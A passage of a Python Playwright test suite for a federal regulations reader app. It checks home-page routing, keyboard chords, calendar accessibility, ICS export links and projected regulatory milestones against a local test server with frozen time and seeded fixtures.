"""In-process Playwright parity suite: behavioral assertions plus strict per-platform
Pillow screenshot baselines, against a real uvicorn serving the fake titles and the
seeded news fixtures.

- Runs under both pytest and `unittest discover` (ImportError guard + skipUnless,
  never pytest.importorskip). With REQUIRE_BROWSER=1 a missing Playwright, Pillow
  or Chromium FAILS instead of skipping, so CI can never silently skip the gate.
- Determinism: frozen browser Date (`page.clock.set_fixed_time`) and frozen server
  "now" (news_api.datetime), fixed fixture timestamps, seeded localStorage,
  `device_scale_factor=1`, `reduced_motion="reduce"`, hidden scrollbars, local
  fonts only, and every non-local request aborted (and asserted on).
- Baselines live in tests/baselines/{linux,darwin,win32}/. Missing baselines FAIL unless
  UPDATE_BASELINES=1 records them.
"""
from __future__ import annotations

import io
import os
import sys
import threading
import time
import unittest
from contextlib import closing
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

REQUIRE_BROWSER = os.environ.get("REQUIRE_BROWSER") == "1"
UPDATE_BASELINES = os.environ.get("UPDATE_BASELINES") == "1"

try:
    from playwright.sync_api import sync_playwright
    HAVE_PLAYWRIGHT = True
except ImportError:
    HAVE_PLAYWRIGHT = False
try:
    from PIL import Image, ImageChops
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False

import uvicorn

from app import calendar as calendar_api, news_store, news_worker, workspaces_store
from app.routers import news as news_api
from app.sources import selection as sources_selection
from app.main import app
from fake_titles import FakeTitles
from tests.base import TRACKED_KEYS, watch_policy_violations
from tests.news_fixtures import FR_DOC_NOTICE, FR_DOC_RULE
from tests.test_api_snapshots import seed_news

BASELINE_ROOT = Path(__file__).resolve().parent / "baselines"
PLATFORM = sys.platform  # darwin / win32 / linux
FROZEN = datetime(2026, 9, 15, 12, 0, 0, tzinfo=timezone.utc)  # a Tuesday
FROZEN_MS = int(FROZEN.timestamp() * 1000)

DESKTOP = {"width": 1280, "height": 800}
MOBILE = {"width": 390, "height": 844}

# Pixel-diff tolerance: antialiasing may wobble a little between runs on one
# platform; structural drift may not.
PIXEL_DELTA = 24          # per-pixel luma delta that counts as "different"
MAX_DIFF_FRACTION = 0.002  # fraction of pixels allowed to differ

_missing = []
if not HAVE_PLAYWRIGHT:
    _missing.append("playwright")
if not HAVE_PIL:
    _missing.append("Pillow")
if REQUIRE_BROWSER and _missing:
    raise RuntimeError(f"REQUIRE_BROWSER=1 but missing: {', '.join(_missing)}. "
                       f"pip install -r reader/requirements-dev.txt && python -m playwright install chromium")


class _FrozenDatetime(datetime):
    @classmethod
    def now(cls, tz=None):
        return FROZEN.astimezone(tz) if tz else FROZEN.replace(tzinfo=None)


class _Env:
    """Module-wide singleton: fake titles + seeded news + uvicorn + one browser."""

    def __init__(self):
        self.external_requests: list[str] = []

    def start(self):
        self.saved_env = {k: os.environ.get(k) for k in TRACKED_KEYS}
        for k in TRACKED_KEYS:
            os.environ.pop(k, None)

        self.fake = FakeTitles()
        self.fake.install()
        seed_news()
        with closing(news_store.connect()) as con:
            # Fixed last-sync times so the News masthead is deterministic and the
            # page's refresh-on-open finds nothing due at the frozen "now".
            ok_at = FROZEN.replace(hour=11, minute=30)
            news_store.record_ok(con, "federal_register", 4, now=ok_at)
            news_store.record_ok(con, "federal_register_pi", 1, now=ok_at)
            con.commit()

        self.patches = [
            mock.patch.object(news_worker, "start", lambda: None),
            mock.patch.object(news_worker, "request_sync", lambda force=False: []),
            mock.patch.object(news_api, "datetime", _FrozenDatetime),
            # The calendar's "today" is the server's Eastern date; freeze it with the page clock.
            mock.patch.object(calendar_api, "datetime", _FrozenDatetime),
        ]
        for p in self.patches:
            p.start()

        uv_config = uvicorn.Config(app, host="127.0.0.1", port=0, log_level="warning", lifespan="on")
        self.server = uvicorn.Server(uv_config)
        self.thread = threading.Thread(target=self.server.run, name="parity-uvicorn", daemon=True)
        self.thread.start()
        deadline = time.time() + 15
        while not self.server.started:
            if time.time() > deadline:
                raise RuntimeError("uvicorn did not start within 15s")
            time.sleep(0.05)
        self.port = self.server.servers[0].sockets[0].getsockname()[1]
        self.base_url = f"http://127.0.0.1:{self.port}"

        self.playwright = sync_playwright().start()
        try:
            self.browser = self.playwright.chromium.launch(args=["--hide-scrollbars"])
        except Exception:
            self.playwright.stop()
            if REQUIRE_BROWSER:
                raise RuntimeError("REQUIRE_BROWSER=1 but Chromium failed to launch. "
                                   "Run: python -m playwright install chromium") from None
            raise unittest.SkipTest("Chromium is not installed (python -m playwright install chromium)") from None

    def stop(self):
        if getattr(self, "browser", None):
            self.browser.close()
        if getattr(self, "playwright", None):
            self.playwright.stop()
        if getattr(self, "server", None):
            self.server.should_exit = True
            self.thread.join(timeout=10)
        for p in getattr(self, "patches", []):
            p.stop()
        if getattr(self, "fake", None):
            self.fake.remove()
        for k, v in getattr(self, "saved_env", {}).items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v


ENV: _Env | None = None


def setUpModule():
    global ENV
    if not (HAVE_PLAYWRIGHT and HAVE_PIL):
        raise unittest.SkipTest(f"browser parity needs: {', '.join(_missing)}")
    ENV = _Env()
    try:
        ENV.start()
    except unittest.SkipTest:
        ENV = None
        raise


def tearDownModule():
    if ENV is not None:
        ENV.stop()


SEED_USAGE = {
    "v": 1, "since": FROZEN_MS - 30 * 86400_000,
    "s": {
        "29|1910.1200": {"n": 14, "t": FROZEN_MS - 3_600_000, "l": "§ 1910.1200", "h": "Hazard communication.", "p": "1910"},
        "29|1910.120": {"n": 6, "t": FROZEN_MS - 7_200_000, "l": "§ 1910.120", "h": "Hazardous waste operations and emergency response.", "p": "1910"},
        "40|261.3": {"n": 3, "t": FROZEN_MS - 86_400_000, "l": "§ 261.3", "h": "Definition of hazardous waste.", "p": "261"},
    },
    "p": {
        "29|1910": {"n": 20, "t": FROZEN_MS - 3_600_000, "h": "Occupational Safety and Health Standards"},
        "40|261": {"n": 3, "t": FROZEN_MS - 86_400_000, "h": "Identification and Listing of Hazardous Waste"},
    },
}


@unittest.skipUnless(HAVE_PLAYWRIGHT and HAVE_PIL, "playwright and Pillow are required")
class BrowserCase(unittest.TestCase):
    viewport = DESKTOP

    def setUp(self):
        super().setUp()
        import json as _json
        workspaces_store.clear()
        sources_selection.reset()
        self.addCleanup(workspaces_store.clear)
        self.addCleanup(sources_selection.reset)
        self.context = ENV.browser.new_context(
            viewport=self.viewport, device_scale_factor=1, reduced_motion="reduce")
        self.addCleanup(self.context.close)
        # Every test in this file also proves its screens stay inside the content security policy.
        self.policy_violations = watch_policy_violations(self, self.context)
        self.external: list[str] = []

        def router(route):
            url = route.request.url
            if url.startswith(ENV.base_url) or url.startswith("data:"):
                route.continue_()
            else:
                self.external.append(url)
                route.abort()

        self.context.route("**/*", router)
        seed = {
            "fontSize": "16",
            "railState": _json.dumps({"panel": None, "collapsed": False, "mode": "pinned", "width": 280}),
            "usage": _json.dumps(SEED_USAGE),
        }
        pairs = ";".join(
            f"localStorage.setItem({_json.dumps(k)}, {_json.dumps(v)})" for k, v in seed.items())
        self.context.add_init_script(f"try{{{pairs}}}catch(e){{}}")

    def open_page(self, hash_route: str, ready_selector: str, state: str = "visible"):
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.goto(f"{ENV.base_url}/#{hash_route}")
        page.wait_for_selector(ready_selector, timeout=15000, state=state)
        page.evaluate("document.fonts.ready")
        return page

    def assert_no_external_requests(self):
        self.assertEqual(self.external, [], "the page tried to reach the network")


class BehaviorTests(BrowserCase):
    def test_overview_and_section_routing(self):
        page = self.open_page("/", ".hm-hero")
        page.wait_for_selector(".hm-news[data-news-loaded='1']", timeout=15000)
        self.assertIn("FRAMEWORK", page.title())
        self.assertIn("What are you looking into", page.inner_text("#view h1"))
        # Peer federal framework launch strip covers all 6 federal frameworks (no state cards)
        systems_text = page.inner_text(".hm-systems")
        for sys_lbl in ("Constitution", "U.S. Code", "Regulations", "Public Laws", "Federal Register", "Unified Agenda"):
            self.assertIn(sys_lbl, systems_text)
        self.assertEqual(page.locator(".hm-sys-card[data-hm-tier='state']").count(), 0)
        # Synced status stays out of the way when all editions are current
        self.assertEqual(page.locator("#hm-updates").count(), 0)
        # No retired split-flap boards remain on Home
        self.assertEqual(page.locator(".sf-board, .sf-cell").count(), 0)
        # Topbar framework switcher stays federal-neutral on Home (not locked to 29 CFR)
        self.assertEqual(page.inner_text("#title-select-num").strip(), "Federal")
        # Work band (Continue reading + Workspaces) and From the Federal Register are on Home
        self.assertIn("Continue reading", page.text_content(".hm-resume"))
        self.assertIn("Workspaces", page.inner_text(".hm-ws"))
        self.assertIn("from the federal register", page.inner_text(".hm-news").lower())
        # Secondary framework drawer is strictly closed on Home (main page)
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        self.assertFalse(page.evaluate("document.documentElement.classList.contains('in-framework')"))
        self.assertEqual(page.locator("#hm-jump-input").count(), 0)
        view_text = page.inner_text("#view").lower()
        for clutter in ("import json", "commands", "connections", "dol inspection sync"):
            self.assertNotIn(clutter, view_text)
        # Entering a section reader opens the secondary framework drawer, compacts the rail, and scopes topbar to 29 CFR
        page.goto(f"{ENV.base_url}/#/section/1910.135")
        page.wait_for_selector("text=protective helmet", timeout=15000)
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('in-framework')"))
        self.assertFalse(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        self.assertEqual(page.inner_text("#title-select-num").strip(), "29 CFR")
        self.assert_no_external_requests()

    def test_home_quick_jump_and_chords(self):
        page = self.open_page("/", ".hm-hero")
        page.wait_for_selector(".hm-news[data-news-loaded='1']", timeout=15000)
        page.locator("#hm-sys-cfr").click()
        page.wait_for_function(
            "() => /^#\\/title\\/\\d+\\/?$/.test(location.hash)",
            timeout=15000,
        )
        page.keyboard.press("g")
        page.keyboard.press("t")
        page.wait_for_selector(".home-hero", timeout=15000)
        self.assertRegex(page.evaluate("location.hash"), r"^#/title/\d+/?$")
        page.keyboard.press("g")
        page.keyboard.press("h")
        page.wait_for_selector(".hm-hero", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/")
        self.assert_no_external_requests()

    def test_home_hero_search_citation_and_ask_modes(self):
        page = self.open_page("/", ".hm-hero")
        page.wait_for_selector(".hm-news[data-news-loaded='1']", timeout=15000)
        # Typing a citation highlights the Citation pill and opens it directly
        page.fill("#hm-hero-input", "1910.1200")
        page.wait_for_selector("#hm-cite-hint:not([hidden])", timeout=5000)
        self.assertEqual(page.inner_text("#hm-hero-submit").strip(), "Open")
        page.click("#hm-hero-submit")
        page.wait_for_selector(".reg-body", timeout=15000)
        self.assertIn("1910.1200", page.evaluate("location.hash"))
        # Back to Home, toggle Ask assistant mode and confirm starter prompts appear
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".hm-hero", timeout=15000)
        page.click("[data-hm-mode='ask']")
        self.assertEqual(page.get_attribute("#hm-desk-form", "data-mode"), "ask")
        self.assertEqual(page.locator("[data-hm-prompt]").count(), 3)
        page.locator("[data-hm-prompt]").first.click()
        page.wait_for_selector("#chat:not([hidden])", timeout=5000)
        self.assert_no_external_requests()

    def test_home_workspace_and_unit_resume(self):
        # Step into a units-mode clause, pin it to a workspace, then verify Home surfaces both.
        page = self.open_page("/section/1910.1200/b", "#btn-pin")
        page.click("#btn-pin")
        page.wait_for_selector("#pin-pop:not([hidden]) input", timeout=15000)
        page.fill("#pin-pop input", "HazCom Program")
        page.keyboard.press("Enter")
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".hm-ws-item", timeout=15000)
        self.assertIn("HazCom Program", page.inner_text(".hm-ws"))
        self.assertIn("1910.1200", page.inner_text(".hm-ws"))
        resume_href = page.locator(".hm-resume-acts a.btn-accent").get_attribute("href")
        self.assertIn("1910.1200/b", resume_href)
        self.assert_no_external_requests()

    def test_units_mode_and_rail(self):
        page = self.open_page("/section/1910.1200", "#view-head")
        page.wait_for_selector(".rail", timeout=15000)
        bars = page.locator(".rail a, .rail button, .rail [data-unit], .rail > *")
        self.assertGreater(bars.count(), 1)
        self.assert_no_external_requests()

    def test_drawer_shortcut(self):
        page = self.open_page("/section/1910.135", "#activity-rail")
        collapsed = "document.documentElement.classList.contains('drawer-collapsed')"
        before = page.evaluate(collapsed)
        page.keyboard.press("ControlOrMeta+b")
        page.wait_for_function(f"{collapsed} !== {str(before).lower()}", timeout=15000)
        page.keyboard.press("ControlOrMeta+b")
        page.wait_for_function(f"{collapsed} === {str(before).lower()}", timeout=15000)
        self.assert_no_external_requests()

    def test_g_chord_navigation(self):
        # On a fresh page so no earlier keyboard interaction has moved focus into
        # an input (the typing guard swallows the chord there).
        page = self.open_page("/section/1910.135", "#activity-rail")
        page.keyboard.press("g")
        page.keyboard.press("n")
        page.wait_for_selector("#news-q", timeout=15000)
        self.assertTrue(page.evaluate("location.hash").startswith("#/news"))
        # Leaving a legal framework retracts the secondary drawer automatically
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        # The news page focuses its search box; blur so the next chord isn't typed into it.
        page.evaluate("document.activeElement && document.activeElement.blur()")
        # G,L navigates directly to the Library main page (secondary drawer stays retracted).
        page.keyboard.press("g")
        page.keyboard.press("l")
        page.wait_for_selector(".lib-front", timeout=15000)
        self.assertTrue(page.evaluate("location.hash").startswith("#/library"))
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        self.assert_no_external_requests()

    def test_alt_digit_navigation(self):
        page = self.open_page("/", "#activity-rail")
        page.keyboard.press("Alt+Digit3")
        page.wait_for_selector("#news-q", timeout=15000)
        self.assertTrue(page.evaluate("location.hash").startswith("#/news"))
        self.assert_no_external_requests()

    def test_calendar_grid_aria_and_keyboard(self):
        # The frozen server "now" is 2026-09-15 in Eastern time.
        page = self.open_page("/calendar", ".cal-front")
        page.wait_for_selector(".cal-grid td[data-day]", timeout=15000)
        self.assertEqual(page.locator(".cal-grid th[role='columnheader']").count(), 7)
        self.assertEqual(page.locator(".cal-grid td[data-day]").count(), 42)
        self.assertIn("September 2026", page.inner_text("#cal-month"))
        self.assertEqual(page.evaluate("location.hash"), "#/calendar")
        # Exactly one day cell is in the Tab sequence and it is the selected day; aria-selected
        # appears only on that cell and aria-current only on today (never aria-selected="false").
        self.assertEqual(page.locator(".cal-grid td[tabindex='0']").count(), 1)
        self.assertEqual(page.locator(".cal-grid td[aria-selected='true']").count(), 1)
        self.assertEqual(page.locator(".cal-grid td[aria-selected='false']").count(), 0)
        self.assertEqual(page.locator(".cal-grid td[tabindex='0']").get_attribute("data-day"), "2026-09-15")
        today = page.locator(".cal-grid td[aria-current='date']")
        self.assertEqual(today.count(), 1)
        self.assertEqual(today.get_attribute("data-day"), "2026-09-15")
        # The seeded rule's effective date is a pill; clicking the day opens its detail panel.
        self.assertGreaterEqual(page.locator("td[data-day='2026-09-30'] .cal-pill").count(), 1)
        page.locator("td[data-day='2026-09-30']").click()
        page.wait_for_selector(".cal-detail .cal-ev", timeout=15000)
        self.assertGreaterEqual(page.locator(".cal-detail .cal-ev[data-k='effective_date']").count(), 1)
        self.assertIn("Sep 30, 2026", page.inner_text(".cal-detail"))
        self.assertEqual(page.evaluate("location.hash"), "#/calendar?date=2026-09-30")
        # PageDown steps a month (same day), moving focus and the hash with it.
        page.locator("td[data-day='2026-09-30']").focus()
        page.keyboard.press("PageDown")
        page.wait_for_function(
            "() => document.querySelector('#cal-month').textContent.includes('October 2026')",
            timeout=15000,
        )
        self.assertEqual(page.evaluate("location.hash"), "#/calendar?date=2026-10-30")
        self.assertEqual(page.locator(".cal-grid td[tabindex='0']").get_attribute("data-day"), "2026-10-30")
        # Shift+PageUp/PageDown step a year without touching the day of the month.
        page.keyboard.press("Shift+PageUp")
        page.wait_for_function(
            "() => document.querySelector('#cal-month').textContent.includes('October 2025')",
            timeout=15000,
        )
        page.keyboard.press("Shift+PageDown")
        page.wait_for_function(
            "() => document.querySelector('#cal-month').textContent.includes('October 2026')",
            timeout=15000,
        )
        # Arrows move the roving focus only; the selected day stays put until Enter.
        page.locator("td[data-day='2026-10-30']").focus()
        page.keyboard.press("ArrowRight")
        self.assertEqual(page.locator(".cal-grid td[tabindex='0']").get_attribute("data-day"), "2026-10-31")
        self.assertEqual(page.locator(".cal-grid td[aria-selected='true']").get_attribute("data-day"), "2026-10-30")
        # Home goes to the week's Sunday; Enter selects the focused day.
        page.keyboard.press("Home")
        self.assertEqual(page.locator(".cal-grid td[tabindex='0']").get_attribute("data-day"), "2026-10-25")
        page.keyboard.press("Enter")
        page.wait_for_function("() => location.hash === '#/calendar?date=2026-10-25'", timeout=15000)
        self.assertEqual(page.locator(".cal-grid td[aria-selected='true']").get_attribute("data-day"), "2026-10-25")
        self.assert_no_external_requests()

    def test_calendar_ics_export_links(self):
        # The toolbar export carries the month on screen; the filter bar travels with it.
        page = self.open_page("/calendar?date=2026-09-30&title=29", ".cal-detail .cal-ev")
        export_href = page.get_attribute("a[data-cal-export]", "href")
        self.assertIn("/api/calendar/export.ics?", export_href)
        self.assertIn("start=2026-09-01", export_href)
        self.assertIn("end=2026-09-30", export_href)
        self.assertIn("title=29", export_href)
        self.assertNotIn("types=", export_href)
        # One deadline on the card is its own calendar file, its id kept as one encoded value.
        single = page.locator(".cal-detail a[data-cal-ics]").first
        href = single.get_attribute("href")
        self.assertTrue(href.startswith("/api/calendar/export.ics?id="))
        self.assertIn("%3A", href)
        self.assertEqual(single.get_attribute("download"), "")
        page.route("**/api/calendar/export.ics*", lambda route: route.fulfill(
            status=200,
            content_type="text/calendar; charset=utf-8",
            body="BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n",
        ))
        with page.expect_download() as downloaded:
            single.click()
        # The server names the file; the link itself only says `download`.
        self.assertEqual(downloaded.value.suggested_filename, "framework-event.ics")
        self.assert_no_external_requests()

    def test_calendar_agenda_and_public_law_sources(self):
        import json as _json
        # A window whose Agenda milestone is month-precision and whose law is an enactment:
        # neither belongs in a day cell, and both need their source chip on to be fetched.
        events = [
            {"id": "fr:2026-17726:effective_date:2026-09-30", "source": "fr", "kind": "effective_date",
             "date": "2026-09-30", "precision": "day", "title": "Powered industrial trucks rule",
             "agency": "osha", "agencies": ["osha"], "doc_type": "Rule", "document_number": "2026-17726",
             "citation": "91 FR 17726", "cfr_refs": [{"title": 29, "part": "1910", "section": "1910.178"}],
             "docket_ids": [], "rins": [],
             "lifecycle": {"publication_date": "2026-08-31", "comments_close_on": None,
                           "effective_on": "2026-09-30", "scheduled_on": None}},
            {"id": "agenda:RIN-1:agenda_nprm:2026-09-01", "source": "agenda", "kind": "agenda_nprm",
             "date": "2026-09-01", "precision": "month", "title": "Powered industrial trucks standard",
             "agency": "osha", "agencies": ["osha"], "doc_type": None, "document_number": "RIN-1",
             "citation": None, "cfr_refs": [{"title": 29, "part": "1910", "section": ""}],
             "docket_ids": [], "rins": ["RIN-1"],
             "lifecycle": {"publication_date": None, "comments_close_on": None,
                           "effective_on": None, "scheduled_on": None},
             "rin": "RIN-1", "edition": "202610"},
            {"id": "plaw:119-1:enacted:2026-09-30", "source": "plaw", "kind": "plaw_enacted",
             "date": "2026-09-30", "precision": "day", "title": "An Act to test calendars",
             "agency": None, "agencies": [], "doc_type": None, "document_number": "119-1",
             "citation": "Public Law 119-1", "cfr_refs": [], "docket_ids": [], "rins": [],
             "lifecycle": {"publication_date": None, "comments_close_on": None,
                           "effective_on": None, "scheduled_on": None},
             "law_id": "119-1"},
        ]
        payload = {"reference_date": "2026-09-15", "start": "2026-09-01", "end": "2026-09-30",
                   "events": events}
        requests = []

        def handle(route):
            url = route.request.url
            if "/export.ics" in url:
                return route.continue_()
            requests.append(url)
            route.fulfill(status=200, content_type="application/json", body=_json.dumps(payload))

        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.route("**/api/calendar", handle)
        page.route("**/api/calendar?*", handle)
        page.goto(f"{ENV.base_url}/#/calendar?date=2026-09-30&source=agenda,plaw")
        page.wait_for_selector(".cal-projected", timeout=15000)
        # The source chips lit from the hash, and a source-only link expands to its kinds.
        self.assertEqual(page.get_attribute("[data-cal-source='agenda']", "aria-pressed"), "true")
        self.assertEqual(page.get_attribute("[data-cal-source='plaw']", "aria-pressed"), "true")
        self.assertEqual(page.get_attribute("[data-cal-source='fr']", "aria-pressed"), "false")
        self.assertEqual(page.locator("[data-cal-kind='agenda_nprm']").count(), 1)
        self.assertEqual(page.locator("[data-cal-kind='comment_deadline']").count(), 0)
        # Projected month-only Agenda step: a grouped banner with a link to its RIN, never a day pill.
        banner = page.locator(".cal-projected")
        self.assertIn("Projected milestones", banner.inner_text())
        self.assertEqual(banner.locator(".cal-projected-row").count(), 1)
        self.assertEqual(banner.locator(".cal-proj-group-label").first.inner_text(), "OSHA")
        self.assertEqual(banner.locator("[data-proj-undated]").count(), 0)
        self.assertIn("Powered industrial trucks standard", banner.inner_text())
        self.assertEqual(
            banner.locator("a.cal-projected-title").get_attribute("href"),
            "#/news/agenda/RIN-1?edition=202610")
        self.assertEqual(page.locator(".cal-grid td[data-day='2026-09-01'] .cal-pill").count(), 0)
        # The enacted law is a row in the month's list, with no cell of its own.
        self.assertEqual(page.locator(".cal-enacted-row").count(), 1)
        self.assertIn("An Act to test calendars", page.inner_text(".cal-enacted"))
        self.assertEqual(
            page.locator("a.cal-enacted-title").get_attribute("href"), "#/law/119-1")
        self.assertEqual(page.locator(".cal-grid td[data-day='2026-09-30'] .cal-pill").count(), 0)
        # Switching the Federal Register chip on refetches with every source and its kinds.
        page.click("[data-cal-source='fr']")
        page.wait_for_selector(".cal-grid td[data-day='2026-09-30'] .cal-pill", timeout=15000)
        page.wait_for_function(
            "() => document.activeElement?.dataset?.calSource === 'fr'", timeout=15000)
        self.assertEqual(
            page.locator(".cal-grid td[data-day='2026-09-30'] .cal-pill").count(), 1)
        self.assertTrue(any("source=agenda,plaw,fr,pi" in url for url in requests), requests)
        self.assertTrue(any("start=2026-09-01" in url for url in requests), requests)
        self.assertIn("source=agenda%2Cplaw%2Cfr%2Cpi", page.evaluate("location.hash"))
        self.assertIn("types=comment_deadline", page.evaluate("location.hash"))
        # Enacted laws never become a pill, even with the source on in the same payload.
        self.assertEqual(page.locator(".cal-grid .cal-pill[data-k='plaw_enacted']").count(), 0)
        self.assert_no_external_requests()

    def test_calendar_dense_projection_month_stays_readable(self):
        import json as _json
        # A real edition's run month: the Agenda carries the whole backlog as `MM/00/YYYY`, so one
        # July can hold over a thousand month-precision steps. The banner groups them by agency,
        # caps each group's preview and sets the run-month placeholders aside as undated.
        def step(n, agency, title, date="2026-07-01", undated=False):
            event = {
                "id": f"agenda:RIN-{n}:agenda_nprm:{date}", "source": "agenda",
                "kind": "agenda_nprm", "date": date, "precision": "month",
                "title": title, "agency": agency, "agencies": [agency] if agency else [],
                "doc_type": None, "document_number": f"RIN-{n}", "citation": None,
                "cfr_refs": [], "docket_ids": [], "rins": [f"RIN-{n}"],
                "lifecycle": {"publication_date": None, "comments_close_on": None,
                              "effective_on": None, "scheduled_on": None},
                "rin": f"RIN-{n}", "edition": "202510",
            }
            if undated:
                event["undated"] = True
            return event

        agencies = ["osha", "epa", "msha", "fda", "uscis", "aphis", "nrc", "fhwa"]
        events = [step(n, "osha", f"OSHA step {n}") for n in range(1, 7)]
        events += [step(100 + i, agency, f"{agency} step") for i, agency in enumerate(agencies[1:])]
        events += [step(1000 + n, "osha", f"Undated step {n}", undated=True) for n in range(1, 41)]
        payload = {"reference_date": "2026-07-15", "start": "2026-07-01", "end": "2026-07-31",
                   "events": events}

        def handle(route):
            if "/export.ics" in route.request.url:
                return route.continue_()
            route.fulfill(status=200, content_type="application/json", body=_json.dumps(payload))

        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.route("**/api/calendar", handle)
        page.route("**/api/calendar?*", handle)
        page.goto(f"{ENV.base_url}/#/calendar?date=2026-07-15&source=agenda")
        page.wait_for_selector(".cal-projected .cal-proj-group", timeout=15000)

        banner = page.locator(".cal-projected")
        self.assertIn("Projected milestones", banner.inner_text())
        # Six agency groups lead; the rest wait behind one reveal.
        self.assertEqual(banner.locator(".cal-proj-group").count(), 6)
        self.assertIn("OSHA", banner.locator(".cal-proj-group-label").first.inner_text())
        show_all = banner.locator("[data-cal-proj-all]")
        self.assertIn("Show 2 more agency groups", show_all.inner_text())
        show_all.click()
        page.wait_for_function(
            "() => document.querySelectorAll('.cal-projected .cal-proj-group').length === 8",
            timeout=15000)
        self.assertIn("Show fewer agency groups", page.inner_text("[data-cal-proj-all]"))
        self.assertTrue(page.evaluate(
            "() => document.activeElement?.hasAttribute('data-cal-proj-all')"))

        # Each group previews three rows; the busiest reveals the rest in place.
        osha_group = banner.locator(".cal-proj-group").first
        self.assertEqual(osha_group.locator(".cal-projected-row").count(), 3)
        more = osha_group.locator("[data-cal-proj-more]")
        self.assertIn("Show 3 more", more.inner_text())
        more.click()
        page.wait_for_function(
            "() => document.querySelector('.cal-projected .cal-proj-group')"
            ".querySelectorAll('.cal-projected-row').length === 6", timeout=15000)
        self.assertTrue(page.evaluate(
            "() => document.activeElement?.dataset?.calProjMore === 'osha'"))

        # The run-month placeholders read as undated, not as a July claim.
        undated = banner.locator("[data-proj-undated]")
        self.assertEqual(undated.locator(".cal-proj-group-label").text_content(), "Date not yet set")
        self.assertEqual(undated.locator(".cal-proj-group-n").inner_text(), "40")
        self.assertIn("no date", undated.inner_text())
        self.assertEqual(undated.locator(".cal-projected-row").count(), 3)
        undated.locator("[data-cal-proj-more]").click()
        page.wait_for_function(
            "() => document.querySelectorAll('[data-proj-undated] .cal-projected-row').length === 40",
            timeout=15000)
        self.assertTrue(
            undated.locator("a.cal-projected-title").first.get_attribute("href")
            .startswith("#/news/agenda/RIN-"))

        # Month steps never become a day pill, however many the month holds.
        self.assertEqual(page.locator(".cal-grid .cal-pill").count(), 0)
        self.assertEqual(page.locator("[data-cal-kind='agenda_nprm']").count(), 1)
        self.assert_no_external_requests()

    def test_calendar_empty_month_and_chord(self):
        # A month with no seeded deadline shows the empty state with its two source links.
        page = self.open_page("/calendar?date=2026-01-15", ".cal-front")
        page.wait_for_selector(".cal-empty", timeout=15000)
        empty = page.inner_text(".cal-empty")
        self.assertIn("No federal deadlines this month", empty)
        self.assertIn("Open the Newsroom", empty)
        self.assertIn("Open the Library", empty)
        self.assertEqual(page.locator(".cal-detail").count(), 0)
        # G D reaches the calendar from inside a legal framework and retracts the drawer.
        page.goto(f"{ENV.base_url}/#/section/1910.135")
        page.wait_for_selector("#activity-rail", timeout=15000)
        page.keyboard.press("g")
        page.keyboard.press("d")
        page.wait_for_selector(".cal-front", timeout=15000)
        self.assertTrue(page.evaluate("location.hash").startswith("#/calendar"))
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        self.assert_no_external_requests()

    def test_calendar_opens_without_a_cfr_title(self):
        # It is a cross-framework route: zero installed CFR titles still renders the grid,
        # not the reader's welcome screen.
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.route("**/api/titles", lambda route: route.fulfill(
            status=200, content_type="application/json", body='[]'))
        page.goto(f"{ENV.base_url}/#/calendar")
        page.wait_for_selector(".cal-front .cal-grid", timeout=15000)
        self.assertEqual(page.locator("#view .welcome").count(), 0)
        self.assertEqual(page.locator(".cal-grid td[data-day]").count(), 42)
        self.assert_no_external_requests()

    def test_calendar_radar_buckets_and_links(self):
        # The radar counts from the server's Eastern today (2026-09-15) to 90 days ahead.
        page = self.open_page("/calendar?view=radar", ".cal-radar-sec[data-cal-bucket='days30']")
        page.wait_for_selector("[data-cal-bucket='days30'] .cal-radar-row", timeout=15000)
        # A browsed day is meaningless to a window that starts today, so the hash carries no date.
        self.assertEqual(page.evaluate("location.hash"), "#/calendar?view=radar")
        bands = page.locator(".cal-radar-sec")
        self.assertEqual(bands.count(), 3)
        self.assertEqual(
            [band.get_attribute("data-cal-bucket") for band in bands.all()],
            ["week", "days30", "days90"],
        )
        week = page.locator("[data-cal-bucket='week']")
        self.assertEqual(week.locator(".cal-radar-row").count(), 0)
        self.assertIn("Nothing due this week", week.inner_text())
        # The seeded final rule takes effect 2026-09-30, fifteen days out.
        days30 = page.locator("[data-cal-bucket='days30']")
        self.assertEqual(days30.locator(".cal-radar-row").count(), 1)
        rule = days30.locator(".cal-radar-row").first
        self.assertEqual(rule.get_attribute("data-k"), "effective_date")
        self.assertIn("Sep 30, 2026", rule.inner_text())
        self.assertEqual(
            rule.locator("a.cal-radar-title").get_attribute("href"), "#/news/fr/2026-17726")
        # The public-inspection filing (2026-11-18) is in days 31–90; the comment deadline
        # (2026-12-15) lands on day 91 and stays outside the window.
        days90 = page.locator("[data-cal-bucket='days90']")
        self.assertEqual(days90.locator(".cal-radar-row").count(), 1)
        self.assertIn("Nov 18, 2026", days90.inner_text())
        # Month returns the grid and the plain hash.
        page.click("[data-cal-view='month']")
        page.wait_for_selector(".cal-grid td[data-day]", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/calendar")
        self.assert_no_external_requests()

    def test_calendar_filters_narrow_write_hash_and_reset(self):
        page = self.open_page("/calendar", ".cal-grid td[data-day]")
        history_before = page.evaluate("history.length")
        self.assertGreaterEqual(page.locator("td[data-day='2026-09-30'] .cal-pill").count(), 1)
        self.assertIn("1 deadline this month", page.inner_text(".cal-count"))
        # Unticking a kind hides its deadline; the filter box keeps focus through the repaint.
        page.locator("[data-cal-kind='effective_date']").click()
        page.wait_for_selector(".cal-filtered", timeout=15000)
        self.assertIn("No deadlines match these filters", page.inner_text(".cal-filtered"))
        self.assertEqual(
            page.evaluate("location.hash"),
            "#/calendar?types=comment_deadline%2Cscheduled_pi",
        )
        self.assertEqual(
